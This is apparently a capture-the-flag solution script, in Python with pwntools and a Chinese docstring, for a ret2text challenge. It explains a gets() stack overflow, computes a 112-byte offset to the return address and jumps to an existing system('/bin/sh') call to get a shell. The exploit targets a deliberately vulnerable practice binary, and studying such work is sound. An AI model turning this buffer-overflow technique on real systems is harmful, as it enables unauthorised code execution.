"""ret2text：目标自身就带有 system("/bin/sh") 的调用片段。

漏洞点
    main() 用 gets(buf) 读入，没有任何长度检查（checksec：NX on / no canary / no PIE）。

可利用片段
    secure() 里有一段「把 "/bin/sh" 放进 [esp]，再 call system@plt」的代码：
        0x0804863a  mov dword ptr [esp], 0x08048763   ; "/bin/sh"
        0x08048641  call system@plt
    从 0x0804863a 进入即可直接 system("/bin/sh")，不需要自己布置参数。

栈偏移
    main() 的反汇编：
        and esp, 0xfffffff0
        add esp, 0xffffff80
        lea eax, [esp + 0x1c]   ; buf
    ebp 满足 ebp % 16 == 8（call 压入返回地址后 push ebp），所以：
        buf = (ebp & ~0xf) - 0x80 + 0x1c = ebp - 0x6c
    覆盖到返回地址需要 0x6c + 4（saved ebp）= 0x70 = 112 字节。
"""

from __future__ import annotations

from pwn import p32

from ..common import finish, start

OFFSET = 0x70
SYSTEM_CALL = 0x0804863A


def payload() -> bytes:
    return b"A" * OFFSET + p32(SYSTEM_CALL)


def main(commands: list[str] | None = None) -> None:
    io = start("ret2text")
    io.recvuntil(b"anything?\n")
    io.sendline(payload())
    finish(io, commands)
